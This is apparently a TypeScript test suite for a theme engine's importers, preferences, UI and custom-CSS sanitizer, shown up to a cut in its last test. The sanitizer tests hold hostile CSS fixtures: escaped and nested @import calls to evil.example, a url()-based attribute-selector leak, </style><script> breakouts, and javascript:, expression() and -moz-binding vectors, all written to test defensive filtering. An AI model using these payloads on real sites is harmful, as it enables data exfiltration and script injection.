import assert from "node:assert/strict";
import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, afterEach, beforeEach, test } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";
import { MessageChannel } from "node:worker_threads";
import { Window } from "happy-dom";
import { buildOnce, domWindow, entryChunk } from "./support.mts";

const channels: MessageChannel[] = [];
globalThis.MessageChannel = class extends MessageChannel {
  constructor() {
    super();
    channels.push(this);
  }
} as unknown as typeof MessageChannel;

const window = domWindow(new Window({ url: "http://theme-engine.test", width: 1024, height: 800 }));
for (const key of [
  "window",
  "document",
  "navigator",
  "HTMLElement",
  "Element",
  "Node",
  "Event",
  "MouseEvent",
  "KeyboardEvent",
  "localStorage",
  "requestAnimationFrame",
  "cancelAnimationFrame",
  "File",
  "FileReader",
]) {
  Object.defineProperty(globalThis, key, { configurable: true, value: window[key] });
}
globalThis.getComputedStyle = window.getComputedStyle.bind(window);
globalThis.IS_REACT_ACT_ENVIRONMENT = true;

const webRoot = fileURLToPath(new URL("..", import.meta.url));
const src = fileURLToPath(new URL("../src/", import.meta.url));
const shared = fileURLToPath(new URL("../../shared/", import.meta.url));

const bundle = await buildOnce({
  root: webRoot,
  configFile: false,
  logLevel: "silent",
  define: { "process.env.NODE_ENV": '"development"' },
  plugins: [
    {
      name: "theme-engine-test-entry",
      resolveId: (id) => (id.endsWith("virtual:theme-engine-tests") ? "\0theme-engine-tests" : undefined),
      load: (id) =>
        id === "\0theme-engine-tests"
          ? `
            export { createElement, act } from "react";
            export { createRoot } from "react-dom/client";
            export { createHighlighterCore } from "shiki/core";
            export { createJavaScriptRegexEngine } from "shiki/engine/javascript";
            export { default as langTs } from "shiki/langs/typescript.mjs";
            export * from ${JSON.stringify(`${shared}theme-preferences.mts`)};
            export * from ${JSON.stringify(`${src}lib/vscodeThemeImport.ts`)};
            export * from ${JSON.stringify(`${src}lib/themeCssSanitizer.ts`)};
            export * from ${JSON.stringify(`${src}lib/openVsxThemes.ts`)};
            export * from ${JSON.stringify(`${src}lib/customThemePackage.ts`)};
            export * from ${JSON.stringify(`${src}lib/themeEngine.ts`)};
            export * from ${JSON.stringify(`${src}lib/t3ThemeSync.ts`)};
            export { ThemeCustomizer } from ${JSON.stringify(`${src}components/ThemeCustomizer.tsx`)};
          `
          : undefined,
    },
  ],
  ssr: { noExternal: true },
  build: { ssr: "virtual:theme-engine-tests", write: false },
});

const entry = entryChunk(bundle);
const testDir = await mkdtemp(join(tmpdir(), "bot-theme-engine-tests-"));
const testEntry = join(testDir, "bundle.mjs");
await writeFile(testEntry, entry.code);

const mod = await import(pathToFileURL(testEntry).href);
const {
  createElement: h,
  act,
  createRoot,
  createHighlighterCore,
  createJavaScriptRegexEngine,
  langTs,
  DEFAULT_THEME_PREFERENCES,
  CUSTOM_CSS_MAX_BYTES,
  parseVsCodeTheme,
  parseHexColor,
  contrastRatio,
  toShikiThemeRegistration,
  sanitizeCustomCss,
  CURATED_OPENVSX_THEMES,
  searchOpenVsxThemes,
  installOpenVsxTheme,
  applyThemePreferences,
  syncFromT3Preferences,
  CUSTOM_THEME_STYLE_ID,
  THEME_PACKAGE_STYLE_ID,
  ThemeCustomizer,
  createGrokBotThemePackage,
  parseCustomThemePackage,
  serializeThemePackage,
  exportActiveThemePackage,
  normalizeThemePreferences,
  loadThemePreferences,
  resolveThemePreferences,
  THEME_PREFERENCES_STORAGE_KEY,
} = mod;

after(async () => {
  for (const channel of channels) {
    channel.port1.close();
    channel.port2.close();
  }
  await window.happyDOM.close();
  await rm(testDir, { recursive: true });
});

let host: HTMLElement;
let root: ReturnType<typeof createRoot>;

beforeEach(() => {
  localStorage.clear();
  document.head.replaceChildren();
  document.body.replaceChildren();
  document.documentElement.className = "";
  document.documentElement.removeAttribute("style");
  for (const key of Object.keys(document.documentElement.dataset)) {
    delete document.documentElement.dataset[key];
  }
  const meta = document.createElement("meta");
  meta.name = "theme-color";
  meta.content = "#000000";
  document.head.appendChild(meta);
  host = document.createElement("div");
  document.body.appendChild(host);
  root = createRoot(host);
});

afterEach(async () => {
  await act(async () => root.unmount());
  document.body.replaceChildren();
});

const setInputValue = async (el: HTMLInputElement | HTMLTextAreaElement, value: string) =>
  act(async () => {
    const proto =
      el.tagName === "TEXTAREA"
        ? window.HTMLTextAreaElement.prototype
        : window.HTMLInputElement.prototype;
    Object.getOwnPropertyDescriptor(proto, "value")!.set!.call(el, value);
    el.dispatchEvent(new window.Event("input", { bubbles: true }));
    el.dispatchEvent(new window.Event("change", { bubbles: true }));
  });

test("VS Code JSONC theme importer strips comments/trailing commas, preserves URLs, maps CSS vars, and extracts Shiki tokenColors", async () => {
  const jsonc = `{
    // Leading line comment
    "name": "Midnight Tokyo // Custom",
    /* Multi-line
       block comment */
    "type": "dark",
    "colors": {
      "editor.background": "#1a1b26",
      "sideBar.background": "#16161e",
      "panel.background": "#181924",
      "editorWidget.background": "#1f2335",
      "input.background": "#13141c",
      "editor.foreground": "#c0caf5",
      "descriptionForeground": "#9aa5ce",
      "focusBorder": "#7aa2f7",
      "button.background": "#3d59a1",
      "button.foreground": "#ffffff",
      "panel.border": "#292e42",
    },
    "tokenColors": [
      {
        "name": "Comment",
        "scope": ["comment", "punctuation.definition.comment"],
        "settings": { "foreground": "#565f89", "fontStyle": "italic", },
      },
      {
        "name": "Keyword",
        "scope": "keyword.control",
        "settings": { "foreground": "#bb9af7", },
      },
    ],
  }`;

  const { theme, warnings } = parseVsCodeTheme(jsonc);
  assert.equal(theme.name, "Midnight Tokyo // Custom");
  assert.equal(theme.type, "dark");
  assert.equal(theme.cssVariables["--bg-app"], "#1a1b26");
  assert.equal(theme.cssVariables["--bg-sidebar"], "#16161e");
  assert.equal(theme.cssVariables["--bg-card"], "#181924");
  assert.equal(theme.cssVariables["--bg-elevated"], "#1f2335");
  assert.equal(theme.cssVariables["--bg-input"], "#13141c");
  assert.equal(theme.cssVariables["--fg"], "#c0caf5");
  assert.equal(theme.cssVariables["--muted"], "#9aa5ce");
  assert.equal(theme.cssVariables["--fg-muted"], "#9aa5ce");
  assert.equal(theme.cssVariables["--line"], "#292e42");
  assert.equal(theme.cssVariables["--border"], "#292e42");
  assert.equal(theme.cssVariables["--accent"], "#7aa2f7");
  assert.equal(warnings.length, 0);

  assert.equal(theme.tokenColors.length, 2);
  assert.equal(theme.tokenColors[0].settings.foreground, "#565f89");
  assert.equal(theme.tokenColors[0].settings.fontStyle, "italic");

  const shikiReg = toShikiThemeRegistration(theme);
  assert.equal(shikiReg.name, theme.id);
  assert.equal(shikiReg.type, "dark");
  assert.equal(shikiReg.bg, "#1a1b26");
  assert.equal(shikiReg.fg, "#c0caf5");
  assert.equal(shikiReg.tokenColors.length, 2);

  // End-to-end Shiki verification: load the extracted VS Code theme into Shiki and highlight TS code.
  const highlighter = await createHighlighterCore({
    engine: createJavaScriptRegexEngine(),
    themes: [shikiReg],
    langs: [langTs],
  });
  try {
    const tokens = highlighter.codeToTokens("// hi\nreturn 1;", {
      lang: "typescript",
      theme: shikiReg.name,
    });
    const commentToken = tokens.tokens[0]?.find((t: { content: string }) => t.content.includes("hi"));
    const keywordToken = tokens.tokens[1]?.find((t: { content: string }) => t.content === "return");
    assert.equal(commentToken?.color?.toLowerCase(), "#565f89");
    assert.equal(keywordToken?.color?.toLowerCase(), "#bb9af7");
  } finally {
    highlighter.dispose();
  }
});

test("VS Code importer applies automatic WCAG contrast safety fallbacks on unreadable themes", () => {
  const lowContrastTheme = JSON.stringify({
    name: "Unreadable Dark",
    type: "dark",
    colors: {
      "editor.background": "#101015",
      "editor.foreground": "#16161c", // virtually invisible dark-on-dark
      descriptionForeground: "#14141a",
      focusBorder: "#131318",
      "button.background": "#f5f5f5",
      "button.foreground": "#eeeeee", // white-on-white button
    },
  });

  const { theme, warnings } = parseVsCodeTheme(lowContrastTheme);
  assert.ok(warnings.length >= 2, "should report contrast fallback adjustments");

  const bg = parseHexColor(theme.cssVariables["--bg-app"])!;
  const fg = parseHexColor(theme.cssVariables["--fg"])!;
  const muted = parseHexColor(theme.cssVariables["--muted"])!;
  const accent = parseHexColor(theme.cssVariables["--accent"])!;
  const pillBg = parseHexColor(theme.cssVariables["--pill"])!;
  const pillFg = parseHexColor(theme.cssVariables["--pill-fg"])!;

  assert.ok(contrastRatio(fg, bg) >= 4.5, `fg contrast ${contrastRatio(fg, bg)} must clear WCAG AA >= 4.5`);
  assert.ok(contrastRatio(muted, bg) >= 3.5, `muted contrast ${contrastRatio(muted, bg)} must stay readable`);
  assert.ok(contrastRatio(accent, bg) >= 3.0, `accent contrast ${contrastRatio(accent, bg)} must clear >= 3.0`);
  assert.ok(contrastRatio(pillFg, pillBg) >= 4.5, `button foreground contrast ${contrastRatio(pillFg, pillBg)} must clear >= 4.5`);
});

test("Custom CSS sanitizer blocks @import, external url(), javascript:, expression(), -moz-binding, behavior:, </style>, and >100KB", () => {
  const malicious = `
    @import url("https://evil.example/steal.css");
    @\\69mport "https://evil.example/escaped.css";
    /* </style><script>alert(1)</script> */
    body {
      background-image: url("https://evil.example/track.png");
      list-style-image: url(http://evil.example/a.gif);
      cursor: url("//evil.example/c.cur");
      content: url("data:image/svg+xml;base64,PHN2Zz48c2NyaXB0PjE8L3NjcmlwdD48L3N2Zz4=");
      width: expression(alert(1));
      -moz-binding: url("https://evil.example/xbl.xml#xss");
      behavior: url(xss.htc);
      --ok-color: #7aa2f7;
    }
    .safe-bg {
      background-image: url("data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=");
    }
    .js { background: url("javascript:alert(1)"); }
    .smuggle { background: -webkit-image-set("https://evil.example/leak.png" 1x); }
    @imp@import "a";ort "https://evil.example/nested.css";
    </st</style>yle><script>alert('nested')</script>
    </style><script>alert('xss')</script>
  `;

  const result = sanitizeCustomCss(malicious);
  assert.equal(result.rejected, false);
  assert.equal(result.ok, false);
  assert.ok(!/@import/i.test(result.css), "must strip @import");
  assert.ok(!/evil\.example/i.test(result.css), "must strip external URLs");
  assert.ok(!/javascript:/i.test(result.css), "must strip javascript: URI");
  assert.ok(!/expression\s*\(/i.test(result.css), "must strip expression()");
  assert.ok(!/-moz-binding/i.test(result.css), "must strip -moz-binding");
  assert.ok(!/behavior\s*:/i.test(result.css), "must strip behavior:");
  assert.ok(!/<\/\s*style/i.test(result.css), "must strip </style>");
  assert.ok(!/image\/svg\+xml/i.test(result.css), "must block SVG data URIs");
  assert.ok(result.css.includes("--ok-color: #7aa2f7"), "preserves safe declarations");
  assert.ok(result.css.includes("data:image/png;base64,"), "allows safe raster data:image/png");

  const codes = new Set(result.violations.map((v: { code: string }) => v.code));
  for (const expected of ["at-import", "external-url", "unsafe-data-uri", "javascript-uri", "expression", "moz-binding", "behavior", "style-breakout"]) {
    assert.ok(codes.has(expected), `expected violation ${expected}, got ${[...codes].join(", ")}`);
  }

  // > 100 KB hard cap rejection
  const oversized = `.x { color: red; }\n`.repeat(Math.ceil((CUSTOM_CSS_MAX_BYTES + 200) / 19));
  const oversizedResult = sanitizeCustomCss(oversized);
  assert.equal(oversizedResult.rejected, true);
  assert.equal(oversizedResult.ok, false);
  assert.equal(oversizedResult.css, "");
  assert.equal(oversizedResult.violations[0]?.code, "size-limit");

  // Double-escaped and comment-interleaved CSS escapes must decode to a fixed point (S1)
  const doubleEscaped = sanitizeCustomCss(`
    @\\5c 69mport "https://evil.example/x.css";
    @\\5c /*x*/69mport "https://evil.example/y.css";
    input[value^="a"]{background:\\5c 75rl(https://evil.example/?a)}
    .ok { color: #22c55e; }
  `);
  assert.equal(doubleEscaped.ok, false);
  assert.doesNotMatch(doubleEscaped.css, /@import|\\69|evil\.example|\\75/i);
  assert.ok(doubleEscaped.css.includes("color: #22c55e"));
  const doubleCodes = new Set(doubleEscaped.violations.map((v: { code: string }) => v.code));
  assert.ok(doubleCodes.has("at-import"));
  assert.ok(doubleCodes.has("external-url"));
});

test("applyThemePreferences applies typography, density, per-Bot accent tint, imported vars, and custom CSS cleanly", () => {
  const tokyo = parseVsCodeTheme(CURATED_OPENVSX_THEMES[0].offlineTheme!, {
    id: CURATED_OPENVSX_THEMES[0].id,
    name: "Tokyo Night",
    source: "openvsx",
  }).theme;

  const prefs = {
    ...DEFAULT_THEME_PREFERENCES,
    themeSource: "openvsx",
    activeThemeId: tokyo.id,
    appearance: "dark",
    importedThemes: [tokyo],
    density: "compact",
    perBotAccentTint: true,
    typography: {
      uiFontSize: 16,
      chatFontSize: 18,
      codeFontSize: 14,
      sansFamily: '"Inter", sans-serif',
      codeFamily: '"JetBrains Mono", monospace',
      composerFamily: '"Inter", sans-serif',
    },
    customCss: ".chat-view .bubble { border-radius: 14px; } @import url('https://evil.test/x.css');",
  };

  const state = applyThemePreferences(prefs, { activeBotColor: "teal", systemDark: true });
  const rootEl = document.documentElement;

  assert.equal(state.dark, true);
  assert.equal(state.palette, "custom");
  assert.equal(rootEl.classList.contains("dark"), true);
  assert.equal(rootEl.dataset.palette, "custom");
  assert.equal(rootEl.dataset.density, "compact");
  assert.equal(rootEl.dataset.botAccentTint, "true");
  assert.equal(rootEl.style.getPropertyValue("--bg-app"), "#1a1b26");
  assert.equal(rootEl.style.getPropertyValue("--ui-font-size"), "16px");
  assert.equal(rootEl.style.getPropertyValue("--chat-font-size"), "18px");
  assert.equal(rootEl.style.getPropertyValue("--code-font-size"), "14px");
  assert.equal(rootEl.style.getPropertyValue("--font-sans"), '"Inter", sans-serif');
  assert.equal(rootEl.style.getPropertyValue("--font-mono"), '"JetBrains Mono", monospace');
  assert.equal(rootEl.style.getPropertyValue("--font-composer"), '"Inter", sans-serif');
  assert.ok(rootEl.style.getPropertyValue("--bot-accent-tint").startsWith("#"), "bot tint resolved to hex");

  const customStyle = document.getElementById(CUSTOM_THEME_STYLE_ID);
  assert.ok(customStyle, "custom style tag mounted");
  assert.ok(customStyle.textContent?.includes("border-radius: 14px"));
  assert.ok(!customStyle.textContent?.includes("@import"));

  // Re-applying with built-in palette clears stale custom CSS vars and bot tint without duplicating style tags.
  const styleRefBefore = customStyle;
  applyThemePreferences(
    {
      ...DEFAULT_THEME_PREFERENCES,
      themeSource: "builtin",
      activeThemeId: "ocean",
      appearance: "light",
      density: "comfortable",
      perBotAccentTint: false,
      customCss: "",
    },
    { activeBotColor: "teal", systemDark: false },
  );

  assert.equal(rootEl.classList.contains("dark"), false);
  assert.equal(rootEl.dataset.palette, "ocean");
  assert.equal(rootEl.dataset.density, "comfortable");
  assert.equal(rootEl.style.getPropertyValue("--bg-app"), "");
  assert.equal(rootEl.style.getPropertyValue("--bot-accent-tint"), "");
  assert.equal(rootEl.dataset.botAccentTint, undefined);
  assert.equal(document.getElementById(CUSTOM_THEME_STYLE_ID), styleRefBefore, "reuses existing <style> node for zero flicker");
  assert.equal(document.querySelectorAll(`#${CUSTOM_THEME_STYLE_ID}`).length, 1);
});

test("syncFromT3Preferences maps defaultTheme, defaultAppearance, and fonts only when matchT3Theme is enabled", () => {
  const t3Settings = {
    settings: {
      defaultTheme: "t3-chat",
      defaultAppearance: "light",
      fontSize: 16,
      codeFontSize: 14,
      fontFamily: '"Geist", sans-serif',
      codeFontFamily: '"Geist Mono", monospace',
      density: "compact",
    },
  };

  // Disabled -> no-op
  const disabledPrefs = { ...DEFAULT_THEME_PREFERENCES, matchT3Theme: false, activeThemeId: "amoled", appearance: "dark" };
  const unchanged = syncFromT3Preferences(t3Settings, disabledPrefs);
  assert.equal(unchanged.activeThemeId, "amoled");
  assert.equal(unchanged.appearance, "dark");

  // Enabled -> syncs palette, appearance, typography, density
  const synced = syncFromT3Preferences(t3Settings, { ...disabledPrefs, matchT3Theme: true });
  assert.equal(synced.themeSource, "t3-sync");
  assert.equal(synced.activeThemeId, "t3-chat");
  assert.equal(synced.appearance, "light");
  assert.equal(synced.density, "compact");
  assert.equal(synced.typography.uiFontSize, 16);
  assert.equal(synced.typography.codeFontSize, 14);
  assert.equal(synced.typography.sansFamily, '"Geist", sans-serif');
  assert.equal(synced.typography.codeFamily, '"Geist Mono", monospace');

  // Also maps popular Open VSX theme names from T3 Code (e.g. "Tokyo Night")
  const vsxSynced = syncFromT3Preferences({ defaultTheme: "tokyo-night", defaultAppearance: "dark" });
  assert.equal(vsxSynced.themeSource, "t3-sync");
  assert.equal(vsxSynced.activeThemeId, "openvsx:enkia.tokyo-night/tokyo-night");
  assert.ok(vsxSynced.importedThemes.some((t: { id: string }) => t.id === vsxSynced.activeThemeId));
});

test("Open VSX client catalog works completely offline with curated themes", async () => {
  const failingFetch: typeof fetch = async () => {
    throw new Error("Network offline");
  };
  const search = await searchOpenVsxThemes("catppuccin", { fetchImpl: failingFetch });
  assert.equal(search.offline, true);
  assert.equal(search.items.length, 2, "finds Catppuccin Mocha and Catppuccin Latte offline");

  const installed = await installOpenVsxTheme(search.items[0], { fetchImpl: failingFetch });
  assert.equal(installed.usedOfflineFallback, true);
  assert.equal(installed.themes[0].name, "Catppuccin Mocha");
  assert.ok(installed.themes[0].tokenColors.length > 0);
});

test("saved preferences with the retired wallpaper field still load, apply, and never paint a wallpaper", () => {
  const legacy = {
    ...DEFAULT_THEME_PREFERENCES,
    activeThemeId: "grove",
    appearance: "light",
    wallpaper: { kind: "gradient", value: "linear-gradient(135deg, #0ea5e9 0%, #10b981 100%)", opacity: 0.4, blur: 2 },
  };
  localStorage.setItem(THEME_PREFERENCES_STORAGE_KEY, JSON.stringify(legacy));
  const loaded = loadThemePreferences();
  assert.equal(loaded.activeThemeId, "grove");
  assert.equal(loaded.appearance, "light");
  assert.equal("wallpaper" in loaded, false);
  assert.equal("wallpaper" in normalizeThemePreferences(legacy), false);

  applyThemePreferences(loaded, { systemDark: false });
  const rootEl = document.documentElement;
  assert.equal(rootEl.dataset.palette, "grove");
  assert.equal(rootEl.dataset.wallpaperKind, undefined);
  assert.equal(rootEl.style.getPropertyValue("--wallpaper-value"), "");
  assert.equal(document.getElementById("threebot-wallpaper-layer"), null);
  assert.ok(!document.getElementById("threebot-theme-runtime")?.textContent?.includes("wallpaper"));
});

test("resolveThemePreferences seeds from the account theme and palette until this device saves its own", () => {
  const seeded = resolveThemePreferences({ theme: "light", palette: "ember" });
  assert.equal(seeded.appearance, "light");
  assert.equal(seeded.activeThemeId, "ember");
  localStorage.setItem(THEME_PREFERENCES_STORAGE_KEY, JSON.stringify({ ...DEFAULT_THEME_PREFERENCES, appearance: "dark", activeThemeId: "iris" }));
  const stored = resolveThemePreferences({ theme: "light", palette: "ember" });
  assert.equal(stored.appearance, "dark");
  assert.equal(stored.activeThemeId, "iris");
});

test("ThemeCustomizer is one calm pane: a single theme and color-theme control, library and CSS tucked into dialogs", async () => {
  let latestPrefs = null as typeof DEFAULT_THEME_PREFERENCES | null;
  const offlineFetch: typeof fetch = async () => {
    throw new Error("offline");
  };
  await act(async () => {
    root.render(
      h(ThemeCustomizer, {
        t3Settings: { defaultTheme: "grove", defaultAppearance: "light", fontSize: 15 },
        activeBotColor: "teal",
        fetchImpl: offlineFetch,
        onAccentChange: () => {},
        accent: "bot",
        onChange: (next: typeof DEFAULT_THEME_PREFERENCES) => {
          latestPrefs = next;
        },
      }),
    );
  });
  const pane = document.querySelector('[data-testid="theme-customizer"]')!;
  const text = pane.textContent ?? "";

  // Exactly one mode picker and one color-theme picker; no inline catalogs, JSON or CSS editors, no wallpaper.
  assert.equal(pane.querySelectorAll('[role="radiogroup"][aria-label="Theme"]').length, 1);
  assert.equal(pane.querySelectorAll('select[aria-label="Color theme"]').length, 1);
  assert.equal(pane.querySelectorAll('[role="radiogroup"][aria-label="Accent"]').length, 1);
  assert.equal(pane.querySelectorAll("textarea").length, 0);
  assert.equal(pane.querySelectorAll('input[type="range"]').length, 0);
  assert.equal(pane.querySelector('[data-testid="openvsx-theme-list"]'), null);
  assert.doesNotMatch(text, /wallpaper/i);
  assert.equal(document.querySelectorAll("[data-bot-modal]").length, 0);

  // Theme mode is one segmented control.
  const dark = [...pane.querySelectorAll<HTMLButtonElement>('[aria-label="Theme"] [role="radio"]')].find((b) => b.textContent?.trim() === "Dark")!;
  await act(async () => dark.click());
  assert.equal(latestPrefs?.appearance, "dark");
  assert.equal(dark.getAttribute("aria-checked"), "true");
  // Arrow keys move between modes.
  await act(async () => dark.dispatchEvent(new window.KeyboardEvent("keydown", { key: "ArrowLeft", bubbles: true })));
  assert.equal(latestPrefs?.appearance, "light");

  // Built-in palette from the unified color-theme select.
  const colorSelect = pane.querySelector<HTMLSelectElement>('select[aria-label="Color theme"]')!;
  assert.deepEqual([...colorSelect.querySelectorAll("optgroup")].map((g) => g.label), ["Built-in"]);
  await act(async () => {
    colorSelect.value = "palette:ocean";
    colorSelect.dispatchEvent(new window.Event("change", { bubbles: true }));
  });
  assert.equal(latestPrefs?.themeSource, "builtin");
  assert.equal(latestPrefs?.activeThemeId, "ocean");
  assert.equal(document.documentElement.dataset.palette, "ocean");

  // Match T3 Code theme.
  const t3Switch = pane.querySelector<HTMLButtonElement>('[aria-label="Match T3 Code theme"]')!;
  await act(async () => t3Switch.click());
  assert.equal(latestPrefs?.matchT3Theme, true);
  assert.equal(latestPrefs?.activeThemeId, "grove");
  assert.equal(document.documentElement.dataset.palette, "grove");

  // Browse or import themes… opens the library dialog; install Tokyo Night from Open VSX (offline catalog).
  const browse = [...pane.querySelectorAll("button")].find((b) => b.textContent?.trim() === "Browse or import themes…")!;
  assert.ok(browse);
  await act(async () => browse.click());
  const library = document.querySelector<HTMLElement>("[data-bot-modal]")!;
  assert.ok(library, "library dialog opens");
  assert.equal(library.getAttribute("role"), "dialog");
  assert.deepEqual([...library.querySelectorAll('[role="tab"]')].map((tab) => tab.textContent), ["Open VSX", "VS Code file", "Installed (0)"]);
  for (const tab of library.querySelectorAll('[role="tab"]')) {
    const panel = document.getElementById(tab.getAttribute("aria-controls")!);
    assert.equal(panel?.getAttribute("role"), "tabpanel", "every tab controls a real panel");
    assert.equal(panel?.hidden, tab.getAttribute("aria-selected") !== "true", "only the selected panel shows");
  }
  const installTokyo = library.querySelector<HTMLButtonElement>('[aria-label="Install Tokyo Night"]')!;
  await act(async () => installTokyo.click());
  assert.equal(latestPrefs?.themeSource, "openvsx");
  assert.equal(latestPrefs?.activeThemeId, "openvsx:enkia.tokyo-night/tokyo-night");
  assert.equal(document.documentElement.style.getPropertyValue("--bg-app"), "#1a1b26");

  // Import a VS Code JSONC theme from the file tab.
  const fileTab = [...library.querySelectorAll<HTMLButtonElement>('[role="tab"]')].find((tab) => tab.textContent === "VS Code file")!;
  await act(async () => fileTab.click());
  assert.equal(fileTab.getAttribute("aria-selected"), "true");
  const jsonArea = library.querySelector<HTMLTextAreaElement>('[aria-label="Or paste the theme’s JSON"]')!;
  await setInputValue(jsonArea, `{ /* test */ "name": "Solar Mint", "type": "dark", "colors": { "editor.background": "#0f172a", "editor.foreground": "#e2e8f0", }, }`);
  const importBtn = [...library.querySelectorAll("button")].find((b) => b.textContent?.trim() === "Import")!;
  await act(async () => importBtn.click());
  assert.equal(latestPrefs?.themeSource, "vscode");
  assert.equal(document.documentElement.style.getPropertyValue("--bg-app"), "#0f172a");
  assert.match(library.textContent ?? "", /Imported Solar Mint\./);

  // Installed tab lists both and can remove one.
  const installedTab = [...library.querySelectorAll<HTMLButtonElement>('[role="tab"]')].find((tab) => tab.textContent?.startsWith("Installed"))!;
  assert.equal(installedTab.textContent, "Installed (2)");
  await act(async () => installedTab.click());
  const removeTokyo = library.querySelector<HTMLButtonElement>('[aria-label="Remove Tokyo Night"]')!;
  await act(async () => removeTokyo.click());
  assert.equal(latestPrefs?.importedThemes.length, 1);
  await act(async () => library.querySelector<HTMLButtonElement>('[aria-label="Close"]')!.click());
  assert.equal(document.querySelectorAll("[data-bot-modal]").length, 0);

  // Installed themes join the same color-theme select.
  assert.deepEqual([...colorSelect.querySelectorAll("optgroup")].map((g) => g.label), ["Built-in", "Installed"]);
  assert.equal(colorSelect.value, `theme:${latestPrefs?.activeThemeId}`);

  // Typography: compact selects, density switch, and per-Bot tint.
  const uiSize = pane.querySelector<HTMLSelectElement>('select[aria-label="Interface text size"]')!;
  await act(async () => {
    uiSize.value = "18";
    uiSize.dispatchEvent(new window.Event("change", { bubbles: true }));
  });
  assert.equal(document.documentElement.style.getPropertyValue("--ui-font-size"), "18px");
  assert.ok([...pane.querySelectorAll("button")].some((b) => b.textContent?.trim() === "Reset"), "reset appears once typography changes");
  await act(async () => pane.querySelector<HTMLButtonElement>('[aria-label="Compact layout"]')!.click());
  assert.equal(document.documentElement.dataset.density, "compact");
  await act(async () => pane.querySelector<HTMLButtonElement>('[aria-label="Tint with Bot color"]')!.click());
  assert.equal(document.documentElement.dataset.botAccentTint, "true");

  // Advanced → Custom CSS lives in its own dialog with live sanitizing and the 100 KB counter.
  assert.match(text, /Off\. Sanitized style overrides, up to 100 KB\./);
  const editCss = [...pane.querySelectorAll("button")].find((b) => b.textContent?.trim() === "Edit CSS…")!;
  await act(async () => editCss.click());
  const cssArea = document.querySelector<HTMLTextAreaElement>('[data-bot-modal] [aria-label="Custom CSS"]')!;
  assert.ok(cssArea);
  await setInputValue(cssArea, `@import "https://evil.example/x.css"; .bubble { letter-spacing: 0.2px; }`);
  const warningsBox = document.querySelector('[data-testid="custom-css-warnings"]');
  assert.ok(warningsBox, "shows sanitizer warning banner");
  assert.match(warningsBox.textContent ?? "", /@import/);
  assert.ok(document.querySelector('[data-testid="custom-css-byte-counter"]')?.textContent?.includes("100.0 KB"));
  const appliedCss = document.getElementById(CUSTOM_THEME_STYLE_ID)?.textContent ?? "";
  assert.ok(appliedCss.includes("letter-spacing: 0.2px"));
  assert.ok(!appliedCss.includes("@import"));
  // Over 100 KB is rejected: the last accepted CSS stays saved.
  await setInputValue(cssArea, "a{}".repeat(CUSTOM_CSS_MAX_BYTES));
  assert.match(document.querySelector('[data-testid="custom-css-warnings"]')?.textContent ?? "", /limited to 100 KB/);
  assert.ok(latestPrefs?.customCss.includes("letter-spacing: 0.2px"));
  const done = [...document.querySelectorAll<HTMLButtonElement>("[data-bot-modal] button")].find((b) => b.textContent?.trim() === "Done")!;
  await act(async () => done.click());
  assert.equal(document.querySelectorAll("[data-bot-modal]").length, 0);
  assert.match(pane.textContent ?? "", /On · /);
});

test("Grok Bot built-in theme and adaptive custom Theme Packages support light/dark modes, UI styles, and sanitized bundled CSS", async () => {
  const rootEl = document.documentElement;

  // 1. Built-in Grok Bot works in both Dark and Light modes and automatically activates uiStyle="grokbot".
  const darkState = applyThemePreferences(
    { ...DEFAULT_THEME_PREFERENCES, activeThemeId: "grokbot", appearance: "dark" },
    { systemDark: true, activeBotColor: "orange", accent: "bot" },
  );
  assert.equal(darkState.dark, true);
  assert.equal(darkState.palette, "grokbot");
  assert.equal(darkState.uiStyle, "grokbot");
  assert.equal(rootEl.dataset.palette, "grokbot");
  assert.equal(rootEl.dataset.uiStyle, "grokbot");
  assert.equal(rootEl.dataset.accent, "bot");
  assert.ok(rootEl.style.getPropertyValue("--active-bot-color").startsWith("#"));
  assert.equal(rootEl.style.getPropertyValue("--bot-accent-tint"), "", "perBotAccentTint remains off");

  const lightState = applyThemePreferences(
    { ...DEFAULT_THEME_PREFERENCES, activeThemeId: "grokbot", appearance: "light" },
    { systemDark: true },
  );
  assert.equal(lightState.dark, false);
  assert.equal(lightState.palette, "grokbot", "Grok Bot stays grokbot in light mode (no midnight fallback)");
  assert.equal(lightState.uiStyle, "grokbot");

  // Explicit uiStyle override lets users combine Grok Bot chrome with any palette or disable it.
  const mixState = applyThemePreferences(
    { ...DEFAULT_THEME_PREFERENCES, activeThemeId: "ocean", appearance: "dark", uiStyle: "grokbot" },
    { systemDark: true },
  );
  assert.equal(mixState.palette, "ocean");
  assert.equal(mixState.uiStyle, "grokbot");
  assert.equal(rootEl.dataset.uiStyle, "grokbot");

  // T3 Code sync aliases recognize "grokbot" / "sand".
  assert.equal(syncFromT3Preferences({ defaultTheme: "grok-bot", defaultAppearance: "light" }).activeThemeId, "grokbot");
  assert.equal(syncFromT3Preferences({ defaultTheme: "sand", defaultAppearance: "dark" }).activeThemeId, "grokbot");

  // 2. Adaptive Custom Theme Pack: round-trip serialize -> parse -> apply in both dark and light + bundled CSS sanitizer.
  const grokPkg = createGrokBotThemePackage({
    customCss: `@import url("https://evil.example/a.css"); .chat-view .bubble { letter-spacing: 0.015em; }`,
  });
  const exportedJson = serializeThemePackage(grokPkg);
  const parsed = parseCustomThemePackage(exportedJson);
  assert.equal(parsed.theme.source, "custom");
  assert.equal(parsed.theme.uiStyle, "grokbot");
  assert.ok(parsed.warnings.some((w: string) => /unsafe/i.test(w)));
  assert.ok(!parsed.theme.customCss?.includes("@import"));
  assert.ok(parsed.theme.customCss?.includes("letter-spacing: 0.015em"));

  const customDark = applyThemePreferences(
    {
      ...DEFAULT_THEME_PREFERENCES,
      themeSource: "custom",
      activeThemeId: parsed.theme.id,
      appearance: "dark",
      importedThemes: [parsed.theme],
      customCss: ".chat-view .bubble { padding-inline: 14px; }",
    },
    { systemDark: true },
  );
  assert.equal(customDark.dark, true);
  assert.equal(customDark.palette, "custom");
  assert.equal(customDark.uiStyle, "grokbot");
  assert.equal(rootEl.style.getPropertyValue("--bg-app"), "#121212");
  assert.equal(rootEl.style.getPropertyValue("--bg-sidebar"), "#0e0e0e");
  assert.equal(customDark.shikiTheme?.type, "dark");

  const pkgStyleEl = document.getElementById(THEME_PACKAGE_STYLE_ID);
  const userStyleEl = document.getElementById(CUSTOM_THEME_STYLE_ID);
  assert.ok(pkgStyleEl && userStyleEl);
